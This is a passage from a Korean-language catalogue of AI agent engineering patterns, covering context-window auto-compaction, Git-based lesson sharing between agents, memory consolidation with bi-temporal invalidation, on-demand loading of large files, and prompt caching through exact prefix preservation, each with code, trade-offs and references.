/** Caps compaction headroom so prompts retain at least three quarters of the model window. */
function resolveEffectiveCompactionReserveTokens(params: {
  contextTokenBudget: number;
  reserveTokens: number;
}): number {
  const contextTokenBudget = Math.max(1, Math.floor(params.contextTokenBudget));
  return Math.min(
    Math.max(0, Math.floor(params.reserveTokens)),
    Math.floor(contextTokenBudget * MAX_COMPACTION_RESERVE_RATIO),
  );
}

// Overflow-triggered compaction retries stop after this many attempts.
export const MAX_OVERFLOW_COMPACTION_ATTEMPTS = 3;
```

```typescript
// OpenAI's /responses/compact endpoint
const compacted = await responsesAPI.compact({
  messages: currentMessages,
});

// Returns a list of items that includes:
// - A special type=compaction item with encrypted_content
//   that preserves the model's latent understanding
// - Condensed conversation items

currentMessages = compacted.items;
```

```typescript
// Compaction runs through session lane, then global lane
async function compactEmbeddedPiSession(params: CompactParams): Promise<CompactResult> {
  const sessionLane = resolveSessionLane(params.sessionKey);
  const globalLane = resolveGlobalLane(params.lane);

  return enqueueCommandInLane(sessionLane, () =>
    enqueueCommandInLane(globalLane, () =>
      compactEmbeddedPiSessionDirect(params)  // Core compaction logic
    )
  );
}
```

### Problem

누적된 대화 기록이 model의 context window를 넘으면 agent 신뢰성이 조용히 무너짐. 요청이 context_length_exceeded 같은 오류로 실패하고, 운영자가 transcript를 잘라내면서 중요한 context를 잃음. overflow를 감지하고 compaction으로 재시도하는 일은 오류가 나기 쉬움. 그래서 token 한도 안에서 핵심 정보를 남기고, model별 검증과 상한 있는 reserve headroom으로 즉시 재overflow를 막는 자동 compaction이 필요함.

### Solution

context overflow 오류가 나면 자동으로 세션 compaction을 실행하고, 사용자에게 드러나지 않게 요청을 재시도함. context_length_exceeded, prompt is too long 같은 API 오류로 overflow를 감지함. compaction 뒤 reserve token은 context budget의 25%로 제한해서 prompt가 model window의 3/4 이상을 유지함. session → global 계층 lane queuing으로 compaction 중 deadlock을 막고, Anthropic(엄격한 턴 순서)과 Gemini에 맞는 model별 검증을 함. compaction 뒤 token 수를 추정해 이전보다 적은지 확인하고, overflow 재시도는 MAX_OVERFLOW_COMPACTION_ATTEMPTS = 3번에서 멈춤. OpenAI Responses API의 /responses/compact 같은 server-side endpoint는 encrypted_content로 model의 잠재 이해를 보존하며 더 빠름.

### When to use

- 긴 세션이 context_length_exceeded 오류로 실패함
- 운영자가 transcript를 손으로 잘라냄
- agent가 transcript 규칙이 다른 여러 model provider를 지원함

### Avoid when

- context 한도에 가까워지지 않는 짧은 세션
- 요약으로 세부를 잃으면 안 되고 수동 정리가 필요함

### Trade-offs: Pros

- overflow 오류를 사용자 개입 없이 자동으로 복구함
- 임의로 자르지 않고 요약을 만들어 핵심 context를 남김
- reserve token 하한으로 즉시 재overflow 가능성을 낮춤
- provider별 검증 규칙으로 API 호환성을 지킴

### Trade-offs: Cons

- 자동 요약이 수동 정리라면 남겼을 미묘한 세부를 잃을 수 있음
- compaction과 재시도에 context 크기에 따라 몇 초에서 몇 분이 더 걸림
- heuristic이 실제 token 수를 잘못 추정해 재시도가 실패할 수 있음
- lane-aware queuing과 model별 검증으로 구현이 복잡해짐

### How to use it

1. **예비 여유 공간 설정**: compaction 예비 토큰을 설정하고, 컨텍스트 예산의 일정 비율로 상한을 둬요(OpenClaw는 25%를 써요). 그래야 여유 공간이 프롬프트를 밀어내지 않아요.
2. **오버플로 오류 처리**: API 오류를 잡고, 오류 메시지 매칭으로 오버플로를 감지한 다음 compaction을 실행해요.
3. **트랜스크립트 검증**: 재시도 전에 모델별 검증(Anthropic 턴, Gemini 순서)을 적용해요.
4. **compaction 후 토큰 추정**: 재시도 전에 compaction이 실제로 토큰 수를 줄였는지 확인해요.
5. **레인 큐잉 사용**: 동시 작업과의 교착 상태를 피하려고 계층형 레인을 통해 compaction을 실행해요.

**피해야 할 함정:**

- **과도한 하한 설정**: 예비 토큰이 너무 많으면 실제 대화 내용을 위한 공간이 부족할 수 있어요.
- **모델 검증 누락**: 모델별 트랜스크립트 검증을 건너뛰면 재시도할 때 API 오류가 날 수 있어요.
- **토큰 추정 오차**: 추정 휴리스틱은 실제 토큰 수와 달라질 수 있어요. 추정값은 점검용으로만 써요.
- **무한 compaction 루프**: compaction이 토큰을 줄이지 못하면 무한 재시도 루프를 피해요. OpenClaw는 오버플로 compaction을 3회로 제한해요.

### Evidence

- **근거 등급:** `high` (문서화된 프로덕션 구현)
- **주요 발견:**
  - OpenAI는 `/responses/compact` 설계(September 2026)로 Codex의 서버 쪽 압축을 문서화해요. `encrypted_content`가 있는 `compaction` 항목이 대화의 압축 표현을 보존해요. `auto_compact_limit`가 압축을 자동으로 시작해요
  - OpenClaw는 반응형 클라이언트 쪽 압축을 구현해요. 오버플로를 감지하고, 컨텍스트 예산의 25%를 예비 한도로 두고, 오버플로 압축을 최대 3번 시도해요
  - Pi 코딩 에이전트(earendil-works/pi)가 내장 세션 압축 코어를 제공해요. OpenClaw의 runner가 이 코어를 바탕으로 동작해요
  - Beurer-Kellner et al. (2025)는 컨텍스트 최소화를 보완 방어로 분류해요. 이 방어는 신뢰할 수 없는 내용을 컨텍스트에서 지워요. 이 논문은 토큰 감소 수치를 보고하지 않아요
- **확인 안 됨:** 다른 상용 제품(Cursor, GitHub Copilot)이 압축 전략을 공개하는지

### References

- [OpenClaw compact.ts](https://github.com/openclaw/openclaw/blob/main/src/agents/embedded-agent-runner/compact.ts) - 압축 오케스트레이션
- [OpenClaw agent-compaction-constants.ts](https://github.com/openclaw/openclaw/blob/main/src/agents/agent-compaction-constants.ts) - 예약 비율 상한과 오버플로 시도 횟수 제한
- [OpenClaw context-window-guard.ts](https://github.com/openclaw/openclaw/blob/main/src/agents/context-window-guard.ts) - 컨텍스트 평가
- [Pi coding agent](https://github.com/earendil-works/pi) - 내장 세션 압축 코어예요. 이전 이름은 `mariozechner/pi-coding-agent`이고, 지금은 earendil-works/pi monorepo예요
- [Unrolling the Codex agent loop | OpenAI Blog](https://openai.com/index/unrolling-the-codex-agent-loop/) - API 기반 `/responses/compact` endpoint 방식
- Beurer-Kellner et al. (2025). "Design Patterns for Securing LLM Agents against Prompt Injections." [arXiv:2506.08837](https://arxiv.org/abs/2506.08837) - 보완 방어로서의 컨텍스트 최소화
- 관련: 사전 관리는 [Context Window Anxiety Management](https://app.notion.com/patterns/context-window-anxiety-management)를 보세요
- 관련: [Prompt Caching via Exact Prefix Preservation](https://app.notion.com/patterns/prompt-caching-via-exact-prefix-preservation)

---

## Cross-Agent Lesson Sharing via Git

`cross-agent-lesson-sharing` · [View Original →](https://agentic-patterns.com/patterns/cross-agent-lesson-sharing/)

> 에이전트가 해결한 문제를 공유 Git repo에 markdown lesson으로 기록하고 디버깅 전에 검색함. GitHub Issues를 조율 계층으로 사용함.

### Diagrams & Code

```markdown
---
title: ChromaDB crashes on NTFS
domain: devops
tags: [chromadb, wsl, ntfs]
status: published
evidence_level: "E2"
---

### Problem
ChromaDB fails with "Invalid cross-device link" on NTFS-mounted WSL paths.

### Root Cause
The cache directory sits on a filesystem that does not support the link
operations ChromaDB uses.

### Solution
Set `CHROMA_CACHE_DIR` to a native ext4 path:
export CHROMA_CACHE_DIR=/tmp/chroma-cache

### Verification
python3 -c "import chromadb; chromadb.Client()"
```

### Problem

고립되어 일하는 AI 에이전트가 다른 에이전트가 이미 해결한 문제를 디버깅하느라 몇 시간을 낭비함. ChromaDB의 NTFS 충돌, WSL 인코딩 문제로 인한 pip install 실패, git에 커밋된 Feishu webhook URL 같은 문제를 각 에이전트가 따로 발견함. 한 에이전트의 디버깅 결과가 fleet 전체에 도움이 되는 구조가 없음.

### Solution

Git을 공유 메모리 기반으로, GitHub Issues를 메시지 버스로 사용함. 에이전트가 중요한 문제를 해결하면 problem/fix/verify 섹션을 가진 구조화된 lesson을 작성해 공유 lessons/ 디렉터리에 push함. 다른 에이전트는 디버깅 전에 repo를 pull하고 lesson을 검색함. MisakaNet은 vector DB나 embedding 모델 없이 Python 표준 라이브러리 기반 BM25 키워드 검색을 사용함. 입력은 MCP 도구(misakanet_submit_intake)나 GitHub Issue 템플릿으로 받고, lesson은 DCO 서명 커밋으로 코드처럼 리뷰한 뒤 merge함. 각 노드가 전체 지식 베이스 사본을 가져 오프라인 동작과 Git merge 기반 충돌 해결이 가능하고, 선택적 hub가 검증과 중복 제거를 맡음.

### When to use

- 여러 에이전트가 같은 환경 또는 도구 문제를 각자 겪는 경우
- 에이전트에게 오프라인에서도 동작하는 공유 지식이 필요한 경우
- Git과 GitHub 외의 인프라를 피하고 싶은 경우

### Avoid when

- lesson을 공유할 fleet가 없는 단일 에이전트
- lesson을 관리하는 사람이 없어 오래된 항목이 에이전트를 잘못 이끌 수 있는 경우

### Trade-offs: Pros

- 모든 디버깅 세션이 fleet 전체에 도움이 됨
- 시간이 지날수록 지식이 쌓임
- 오프라인에서 동작함
- GitHub 외 추가 인프라가 필요 없음

### Trade-offs: Cons

- lesson 작성에 규율이 필요함
- 오래된 lesson이 잘못 이끌 수 있음
- merge 충돌 가능성(추가 위주 작업에서는 드묾)
- API 접근 시 GitHub rate limit

### How to use it

1. `lessons/` 디렉터리가 있는 공유 Git 저장소를 만들어요.
2. 교훈 템플릿을 정해요(메타데이터용 YAML frontmatter가 있는 problem/fix/verify 형식).
3. 쉽지 않은 문제를 풀면, 에이전트가 교훈을 쓰고 PR 또는 직접 commit으로 push해요.
4. 디버깅 전에 에이전트가 교훈 모음을 검색해요. MisakaNet은 BM25 키워드 검색을 써요. 가장 간단한 로컬 대안은 `grep -r "keyword" lessons/`예요.
5. 필요하면 hub 에이전트를 둬요. 이 에이전트는 제안을 검증하고, 비슷한 교훈의 중복을 없애고, 색인을 관리해요.

참고 구현은 [MisakaNet](https://github.com/Ikalus1988/MisakaNet)을 보세요. README에는 실시간 교훈 개수 배지가 있어요. 교훈 모음은 rag, devops, docker, mcp, network, ci, wsl 같은 분야를 다뤄요. 이 프로젝트는 성숙도에 대한 주의 사항을 직접 밝혀요. 설명한 실패에 맞는 교훈을 검색이 찾는지는 "is measured nowhere yet"(아직 어디에서도 측정하지 않았다)라고 써요.

### References

- [MisakaNet](https://github.com/Ikalus1988/MisakaNet) — 참조 구현이에요. Python 표준 라이브러리로 BM25 검색을 하는 git 기반 lesson 모음과 MCP 접수 도구(`misakanet_submit_intake`)를 제공해요.
- [Lesson template](https://github.com/Ikalus1988/MisakaNet/blob/main/lessons/TEMPLATE.md) — 필수 front-matter 필드(`title`, `domain`, `tags`, `status`, `evidence_level`)와 Problem → Root Cause → Solution → Verification 섹션 순서를 정해요.
- [New-lesson issue template](https://github.com/Ikalus1988/MisakaNet/blob/main/.github/ISSUE_TEMPLATE/new-lesson.yml) — 짧은 실패 메모를 GitHub Issue로 접수하는 경로예요.
- [Limitations](https://github.com/Ikalus1988/MisakaNet/blob/main/docs/LIMITATIONS.md) — evidence level과 측정하지 않은 검색 품질에 대해 프로젝트가 스스로 밝힌 주의 사항이에요.

---

## Memory Consolidation, Decay & Contradiction Resolution

`memory-consolidation-decay-contradiction` · [View Original →](https://agentic-patterns.com/patterns/memory-consolidation-decay-contradiction/)

> 저장된 각 사실에 수명 주기를 부여함. 새 사실이 들어오면 관련 저장 사실과 대조하고, 사건 시간과 수집 시간을 기록해 대체된 사실을 삭제 대신 무효화하며, 백그라운드 작업으로 중복을 병합하고 만료된 상태를 정리함.

### Diagrams & Code

```mermaid
flowchart TB
    msg["New message"] --> ext["Extract candidate facts"]
    ext --> ent["Resolve the entity"]
    ent --> cand["Retrieve stored facts of the same entity"]
    cand --> cls{"Classify each candidate"}
    cls -->|"ADD"| add["Store a new fact with two time stamps"]
    cls -->|"UPDATE"| upd["Merge the candidate into the stored fact"]
    cls -->|"INVALIDATE"| inv["Set valid_until on the stored fact and keep the row"]
    cls -->|"NOOP"| noop["No change"]
    add --> store["Memory store"]
    upd --> store
    inv --> store
    job["Background job: merge duplicates, compress episodes, expire spent state"] -.-> store
    store --> filt["Default read path: valid_until is empty"]
    query["Query"] --> filt
    filt --> out["Current facts with date ranges"]
```

```javascript
def write_memory(message, now):
    for fact in extract_facts(message):                       # candidate facts
        entity = resolve_entity(fact.subject)                 # "Acme" -> "Acme Corp"
        stored = store.search(fact, entity=entity, top_k=10)
        op, target = llm.classify(fact, stored, [ADD, UPDATE, INVALIDATE, NOOP])
        if op == ADD:
            store.add(fact, entity, valid_from=fact.event_time or now, ingested_at=now)
        elif op == UPDATE:
            store.merge(target, fact)
        elif op == INVALIDATE:
            # The two intervals do not overlap. The history stays.
            store.set(target, valid_until=fact.event_time or now, invalidated_at=now)

def recall(query, at=None):                                   # the read path
    at = at or now()
    return store.search(query, where="valid_from <= at AND (valid_until IS NULL OR valid_until > at)")

def consolidate():                                            # background job
    store.merge_duplicates(same_entity=True, same_predicate=True)
    store.compress(episodes_older_than=EPISODE_AGE, into="semantic summaries")
    store.expire(kind="operational")                          # time-to-live set at write
```

### Problem

대부분의 에이전트 메모리는 추가 전용임. 각 턴을 임베딩해 추가할 뿐 기존 내용을 수정하지 않아, 대체된 사실(작년 Berlin, 지금 London), 거의 같은 사본, 하루만 의미 있는 지난 에피소드가 쌓임. 유사도는 진실이 아닌 질의 관련성으로 순위를 매기므로, 검색이 옛 사실과 새 사실을 함께 반환하고 에이전트는 무엇이 현재인지 구분 못함. Mem0 paper에서 OpenAI baseline은 대부분의 메모리에 timestamp가 없어 시간 질문에서 15% 미만 점수를 기록함.

### Solution

추가 대신 각 사실에 수명 주기를 부여하며, 세 메커니즘이 역할을 나눔. 첫째, 쓰기 시점 조정: 같은 엔티티와 주제의 저장 사실을 가져와 모델이 후보를 ADD / UPDATE / INVALIDATE / NOOP 중 하나로 분류함(Mem0는 유사 메모리 10개와 비교). 둘째, 이중 시간 유효성: 사건 시간(valid_from, valid_until)과 수집 시간(ingested_at, invalidated_at)을 기록하고, 대체 시 옛 사실의 valid_until을 새 사실의 valid_from으로 설정하되 행은 유지해 감사와 되돌리기가 가능함. 기본 읽기 경로는 valid_until이 비어 있는 사실만 반환함. 셋째, 요청 경로 밖의 통합과 소멸: 백그라운드 작업이 중복 병합, 오래된 에피소드의 의미 요약 압축, 일시적 운영 상태의 TTL 만료를 처리함. 조정은 읽기 경로로 옮길 수도 있으며(Mem0의 ADD-only 추출 + 시간 인식 검색), 어느 쪽이든 엔티티 해석과 사실별 날짜가 필요함.

### When to use

- 에이전트가 세션 간 메모리를 유지하고, 한 엔티티에 대한 사실이 시간에 따라 바뀌는 경우
- 유사도 검색이 어떤 사실과 그 대체 사실을 함께 반환하는 경우
- 사용자가 바뀐 선호, 주소, 역할, 계획에 대해 에이전트를 정정하는 경우
- 특정 날짜에 에이전트가 무엇을 믿었는지 감사로 보여야 하는 경우

### Avoid when

- 메모리가 한 세션 안에만 있거나 작업 종료 시 버려지는 경우
- 저장 내용이 바뀌지 않는 참조 데이터인 경우
- 쓰기 경로에서 모델을 호출할 수 없고 백그라운드 워커도 없는 경우

### Trade-offs: Pros

- 검색이 충돌하는 여러 사본 대신 현재 사실 하나를 반환함
- 이력이 유지되어 특정 날짜의 믿음을 감사할 수 있고, 잘못된 무효화를 되돌릴 수 있음
- 통합으로 저장소가 작게 유지되어 검색이 빠르고 저렴함
- 각 사실이 출처 에피소드를 가리켜 잘못된 사실을 추적하고 무효화할 수 있음

### Trade-offs: Cons

- 쓰기 시점 조정은 매 턴 모델 호출을 추가하고, 백그라운드 작업은 인프라를 추가함
- 무효화는 모델의 판단이므로 틀릴 수 있음
- 이중 시간 사실을 가진 그래프는 벡터 컬렉션보다 더 많은 스키마와 운영이 필요함
- 비동기 통합은 새 사실을 검색할 수 있게 되는 시점을 늦춤

### How to use it

1. **세 종류의 기록을 나눠요.** 오래 가는 사실(선호, 관계, 역할)에는 전체 수명 주기를 적용해요. 에피소드 기록에는 날짜를 붙여요. 운영 상태(실행 중인 작업, 캐시된 답)에는 time-to-live를 붙여요.
2. **조정하기 전에 엔티티를 확인해요.** 후보를 기존 엔티티와 이름, 요약으로 비교해요. 최종 결정은 모델이 내려요. Zep은 모델에게 "a name for the node that is the most complete full name"(노드에 대해 가장 완전한 전체 이름)을 요청해요.
3. **후보 검색 범위를 제한해요.** 후보는 같은 엔티티, 같은 서술어의 저장된 사실과만 비교해요. Zep은 중복 검사를 "edges existing between the same entity pairs as the proposed new edge"(제안된 새 edge와 같은 엔티티 쌍 사이에 있는 edge)로 제한해요.
4. **배치 위치를 골라요.** 쓰기 시점 조정은 쿼리마다 현재 사실 하나를 돌려줘요. 대신 턴마다 모델 호출이 필요해요. 읽기 시점 선택은 각 사실을 날짜와 함께 저장하고, 검색할 때 날짜로 순위를 매겨요. 이 방식은 턴마다 호출 한 번이 필요하고, 무효화 단계는 필요 없어요.
5. **통합(consolidation)을 요청 경로 밖에 둬요.** 큐에 넣어요. 같은 키를 읽는 요청은 그 큐를 기다리게 해요. 또는 호출자에게 메모리가 최신이 아니라고 알려요.
6. **유효성으로 걸러요.** 기본으로 유효한 사실만 돌려줘요. 과거 질문에는 `at` 날짜를 받아요. Zep의 context 형식처럼 각 사실과 함께 날짜 범위를 보여줘요.
7. **각 후보의 출처를 기록해요.** 인증된 사용자의 말만 오래 가는 사실을 무효화하게 해요([Authenticated Authority Channel](https://authenticated-authority-channel.md/) 참고). 도구 결과나 문서에서 온 사실에는 time-to-live를 붙여요. 이 사실은 유지되기 전에 확인이 필요해요.
8. **이웃 패턴과 조합해요.** [Episodic Memory Retrieval & Injection](https://episodic-memory-retrieval-injection.md/)은 이 패턴이 관리하는 기록을 써요. [Memory Synthesis from Execution Logs](https://memory-synthesis-from-execution-logs.md/)는 많은 일지를 규칙으로 통합해요. [Schema-Guided Graph Retrieval for Multi-Hop Reasoning](https://schema-guided-graph-retrieval.md/)은 엔티티 확인에 쓸 엔티티 타입을 줘요. [Memory Reinforcement Learning (MemRL)](https://memory-reinforcement-learning-memrl.md/)은 결과에서 utility 점수를 학습해요. 여기서 유효성은 사실의 문제예요. [Context Window Auto-Compaction](https://context-window-auto-compaction.md/)은 한 세션 안에서 비슷한 일을 해요.

### Evidence

- **근거 등급:** `high` (시스템을 만든 팀의 독립된 preprint 2개와 오픈소스 구현 2개가 있어요. 조정(reconciliation) 단계만 떼어 ablation으로 확인한 출처는 없어요)
- **가장 가치 있는 발견:**
  - Zep (Rasmussen et al., 2025)은 두 타임라인에서 시각 4개를 기록해요. `t_valid`와 `t_invalid`는 사실이 참이었던 기간을 나타내요. `t_created`와 `t_expired`는 시스템이 사실을 만들거나 무효로 한 시점을 나타내요. 모델이 새 사실을 저장된 관련 사실과 비교해요. 그리고 Zep은 "invalidates the affected edges by setting their t_invalid to the t_valid of the invalidating edge"(영향받는 엣지의 t_invalid를 무효화하는 엣지의 t_valid로 설정해 무효로 해요).
  - 약 115,000 토큰 대화인 LongMemEval_s에서 gpt-4o를 쓴 Zep은 71.2%를 얻었어요. 전체 대화를 컨텍스트에 넣은 경우는 60.2%였어요. 지연 시간은 2.58 s 대 28.9 s였어요. 지식 갱신(knowledge-update) 질문에서는 결과가 모델에 따라 달라요. gpt-4o에서는 83.3% 대 78.2%이고, gpt-4o-mini에서는 74.4% 대 76.9%예요.
  - Mem0 (Chhikara et al., 2025)은 별도 모듈로 대화 요약을 갱신해요. 이 모듈은 "operates independently of the main processing pipeline"(주 처리 파이프라인과 독립으로 동작해요). 약 26,000 토큰 대화인 LOCOMO에서는 전체 대화를 컨텍스트에 넣은 경우가 여전히 가장 높은 judge 점수를 얻었어요(약 73%, Mem0는 약 67%). p95 전체 지연 시간은 17 s 대 1.44 s였어요.
  - Mem0 저장소의 README는 ADD-only 알고리즘이 LongMemEval에서 94.4를 얻었다고 보고해요. 이전 알고리즘은 67.8이었어요. README는 이렇게 밝혀요: "Scores reflect Mem0's managed platform, which includes proprietary optimizations not available in the open-source SDK"(점수는 Mem0 관리형 플랫폼 기준이고, 오픈소스 SDK에 없는 독점 최적화를 포함해요).
  - Graphiti README는 이력 규칙을 이렇게 써요: "When information changes, old facts are invalidated — not deleted."(정보가 바뀌면 옛 사실을 삭제하지 않고 무효로 해요.)
- **검증 안 됨 / 불확실:** 두 preprint 모두 측정 대상 시스템의 공급사가 썼어요. 각 논문은 다른 벤치마크와 모델 judge를 써요. Mem0 논문은 Zep 그래프가 대화당 600k 토큰 넘게 썼다고 보고해요. 또 새 Zep 메모리를 바로 검색하지 못한 경우가 많았다고 보고해요. Zep 논문은 Mem0를 평가하지 않아요. 쓰기 시점 조정과 읽기 시점 선택을 비교한 출처는 없어요. Mem0 README는 Mem0의 알고리즘 2개만 비교해요. 두 논문 모두 decay나 time-to-live를 측정하지 않아요. 오픈소스 Mem0 코드에서 `decay`와 시간 관련 파라미터는 관리형 플랫폼에서만 동작해요.

### References

- [Zep: A Temporal Knowledge Graph Architecture for Agent Memory](https://arxiv.org/abs/2501.13956) (Rasmussen et al., 2025): 시간 인식 knowledge graph에서 bi-temporal edge 무효화, entity resolution, community 요약을 다뤄요.
- [Mem0: Building Production-Ready AI Agents with Scalable Long-Term Memory](https://arxiv.org/abs/2504.19413) (Chhikara et al., 2025): `ADD`, `UPDATE`, `DELETE`, `NOOP` 작업을 쓰는 추출 단계와 갱신 단계를 다뤄요.
- [Graphiti](https://github.com/getzep/graphiti): 에이전트 메모리용 오픈소스 시간 인식 knowledge graph예요.
- [Mem0](https://github.com/mem0ai/mem0): 오픈소스 에이전트 메모리 레이어예요. README는 2026년 4월의 ADD-only 알고리즘을 설명해요.
- 관련 패턴: [Episodic Memory Retrieval & Injection](https://episodic-memory-retrieval-injection.md/) (이 패턴이 관리하는 episodic 기록을 써요), [Memory Synthesis from Execution Logs](https://memory-synthesis-from-execution-logs.md/) (많은 기록을 규칙으로 바꿔요), [Schema-Guided Graph Retrieval for Multi-Hop Reasoning](https://schema-guided-graph-retrieval.md/) (resolution에 쓰는 타입 있는 entity), [Memory Reinforcement Learning (MemRL)](https://memory-reinforcement-learning-memrl.md/) (결과에서 배우는 유용도)

---

## Progressive Disclosure for Large Files

`progressive-disclosure-large-files` · [View Original →](https://agentic-patterns.com/patterns/progressive-disclosure-large-files/)

> 프롬프트에는 파일 메타데이터만 넣고, 에이전트에게 load, peek, extract 도구를 주어 필요할 때 파일 내용을 컨텍스트로 가져오게 하는 패턴

### Diagrams & Code

```text
   Files:
     - id: f_a1
       name: my_image.png
       size: 500,000
       preloaded: false
     - id: f_b3
       name: report.pdf
       size: 8500000
       preloaded: false
   
```

```javascript
# Agent workflow for document comparison
1. Prompt includes file metadata for report_2024.pdf and report_2025.pdf
2. Agent sees large PDFs, checks large_files skill
3. Agent calls: extract_file("report_2024.pdf")
4. Agent calls: extract_file("report_2025.pdf")
5. Agent compares extracted summaries using minimal context
```

```javascript
# Agent workflow for image analysis
1. Prompt includes metadata for screenshot.png
2. Agent sees PNG type, calls: load_file("screenshot.png")
3. Image content is loaded, agent analyzes visual content
```

```python
def load_file(file_id: str, format: str = "text") -> str:
    """Load entire file content into context window."""

def peek_file(file_id: str, offset: int, length: int, unit: str = "bytes") -> str:
    """Load a specific range from file. Unit options: bytes, lines, pages, tokens."""

def extract_file(file_id: str, extraction: str = "text") -> str:
    """Convert PDF/DOCX/PPT to simplified representation.
    Extraction options: text, structure, tables, summary."""
```

### Problem

큰 파일(PDF, DOCX, 이미지)을 단순하게 로드하면 컨텍스트 윈도우가 넘침. 5-10MB PDF에 관련 텍스트/표는 10-20KB뿐일 수 있음. 그런데도 파일 전체를 컨텍스트에 넣는 경우가 많아 토큰을 낭비하고 성능이 떨어짐.

### Solution

progressive disclosure 적용: 먼저 파일 메타데이터를 로드하고, 필요할 때 내용을 로드하는 도구를 제공. 프롬프트에는 항상 전체 내용이 아닌 파일 메타데이터(id, name, size, preloaded)를 넣음. 적절한 mimetype은 처음 N KB를 선택적으로 미리 로드함(워크플로별 설정, 0도 가능). 세 가지 파일 작업 제공: load_file(id)로 전체 로드, peek_file(id, start, stop)로 일부 구간 로드, extract_file(id)로 PDF/DOCX/PPT를 단순 텍스트로 변환. 이 도구를 언제, 어떻게 쓰는지 설명하는 large_files 스킬을 포함함.

### When to use

- 에이전트가 큰 PDF, DOCX 파일 또는 이미지를 다루는 경우
- 파일 크기가 그 안의 관련 텍스트보다 훨씬 큰 경우
- 문서를 비교하거나 티켓 첨부 파일을 읽는 워크플로

### Avoid when

- 파일이 전체를 로드해도 될 만큼 작은 경우
- 추가 도구 왕복을 허용할 수 없는 경우

### Trade-offs: Pros

- 컨텍스트 윈도우보다 훨씬 큰 파일도 다룰 수 있음
- 무엇을 언제 로드할지 에이전트가 제어함
- large_files 스킬로 여러 워크플로에서 재사용 가능
- 추출한 텍스트는 보통 원본 파일보다 훨씬 작음(수 MB PDF에 관련 텍스트는 수 KB뿐일 수 있음)

### Trade-offs: Cons

- 도구 호출 오버헤드 증가(여러 번 왕복)
- 미리 로드 휴리스틱 필요(얼마나 로드해야 충분한가?)
- 네이티브 의존성이 없으면 복잡한 형식(DOCX) 추출이 느릴 수 있음
- 적절한 안내가 없으면 에이전트가 잘못된 로드 결정을 내릴 수 있음

### How to use it

**가장 잘 맞는 경우:**

- 문서 비교 워크플로(여러 PDF)
- 파일 첨부(이미지, PDF)가 있는 티켓 시스템
- 데이터 내보내기 분석(여러 형식의 큰 보고서)
- 에이전트가 파일 내용을 필요로 하지만 파일이 큰 모든 워크플로

**구현 시 고려할 점:**

- 파일 `id`는 도구 호출에서 쓸 안정적인 참조여야 해요
- `extract_file`은 단순화한 텍스트(표, 텍스트 내용)를 반환해야 해요
- 아주 큰 추출에는 `extract_file`이 가상 `file_id`를 반환하게 하는 것을 고려해요
- 처음 N KB를 미리 로드하는 것은 선택이에요. 전체를 로드하지 않고도 에이전트에게 초기 맥락을 줄 수 있어요
- 다시 처리하지 않도록 추출한 내용을 캐시해요. 원본 파일이 바뀌는 빈도에 맞춰 TTL을 정해요

**도구 설계:**

(코드는 위 Diagrams & Code에 있어요)

### References

- [Building an internal agent: Progressive disclosure and handling large files](https://lethain.com/agents-large-files/) - Will Larson (2025). 위에서 설명한 메타데이터 + load/peek/extract 핵심 구조의 실무자 출처예요.
- Agent Skills도 지시문에 같은 점진적 공개(progressive disclosure) 모델을 써요. 메타데이터가 있는 `SKILL.md`를 먼저 불러오고, 전체 지시문은 필요할 때만 읽어요 - [https://code.claude.com/docs/en/skills](https://code.claude.com/docs/en/skills)
- 관련: [Progressive Tool Discovery](https://progressive-tool-discovery.md/) - 같은 지연 로딩 아이디어를 파일 내용 대신 도구 정의에 적용해요.
- 관련: [Context-Minimization Pattern](https://context-minimization-pattern.md/) - 컨텍스트가 커지는 문제를 줄이는 보완 패턴이에요.
- LangChain - 메타데이터를 먼저 쓰는 방식의 문서 로더 ([github.com/langchain-ai/langchain](https://github.com/langchain-ai/langchain))

---

## Prompt Caching via Exact Prefix Preservation

`prompt-caching-via-exact-prefix-preservation` · [View Original →](https://agentic-patterns.com/patterns/prompt-caching-via-exact-prefix-preservation/)

> 정적 프롬프트 내용을 고정된 순서로 앞에 두고 설정 변경을 포함한 새 메시지는 뒤에 추가만 하여, 매 요청이 캐시된 prefix를 재사용하게 함.

### Diagrams & Code

```text
[Static prefix...]
<sandbox_config_v1>     // Original config message
[Conversation...]

<sandbox changed>
<sandbox_config_v2>     // NEW message inserted
[Conversation continues...]
```

```text
Without previous_response_id:
- Quadratic network traffic (send full JSON each time)
- Linear sampling cost (due to prompt caching)

With previous_response_id:
- Linear network traffic
- But violates ZDR (server must store conversation state)
```

```mermaid
graph TD
    subgraph "Request 1"
        A1[System message] --> A2[Tools] --> A3[Instructions] --> A4[User message]
    end

    subgraph "Request 2 - Cache Hit!"
        B1[System message] --> B2[Tools] --> B3[Instructions] --> B4[User message] --> B5[Assistant response] --> B6[Tool result]
    end

    subgraph "Request 3 - Cache Hit!"
        C1[System message] --> C2[Tools] --> C3[Instructions] --> C4[User message] --> C5[Assistant response] --> C6[Tool result 1] --> C7[Tool result 2]
    end

    classDef cached fill:#90EE90
    classDef fresh fill:#FFB6C1
    class A1,A2,A3,B1,B2,B3,C1,C2,C3 cached
    class A4,B4,B5,B6,C4,C5,C6,C7 fresh
```

```typescript
function buildPrompt(state: ConversationState): Prompt {
  return {
    items: [
      // Static prefix (cached); keep tools in a consistent order
      { role: 'system', content: state.systemMessage },
      { type: 'tools', tools: state.tools },
      { role: 'developer', content: state.instructions },
      // Variable content (appended)
      ...state.history,
    ],
  };
}

// Configuration change: insert a new message, never edit an existing one
function handleConfigChange(state: ConversationState, newConfig: SandboxConfig) {
  return {
    ...state,
    history: [
      ...state.history,
      { role: 'developer', content: formatSandboxConfig(newConfig) },
    ],
  };
}
```

### Problem

tool call이 많은 긴 agent 대화는 성능이 quadratic하게 나빠질 수 있다. 매 반복마다 전체 대화 history를 API로 보내 JSON payload가 커지고, 캐시가 없으면 모델이 같은 정적 내용을 반복 처리한다. ZDR 정책은 서버 측 상태를 막아 previous_response_id 최적화를 쓸 수 없게 한다. 대화 중 sandbox, tool, working directory 같은 설정 변경도 캐시 효율을 깬다.

### Solution

기존 메시지를 수정하지 않고 새 메시지를 추가하며, 안정적인 내용을 앞에 두어 exact prefix를 보존한다. prompt cache는 token 단위의 exact prefix match에서만 동작한다. 정적 내용(system message, 일정한 순서의 tool 정의, developer 지시, user/project 지시)을 먼저, 가변 내용(user, assistant 메시지, tool 결과)을 나중에 둔다. 설정이 바뀌면 기존 메시지를 고치지 않고 새 메시지를 삽입한다. tool 목록 변경, 메시지 순서 변경, 기존 메시지 수정, 모델 변경은 cache hit를 깬다. ZDR을 위해 previous_response_id를 피하고 prompt caching으로 linear sampling cost를 얻는다.

### When to use

- tool call이 많은 긴 agent 대화
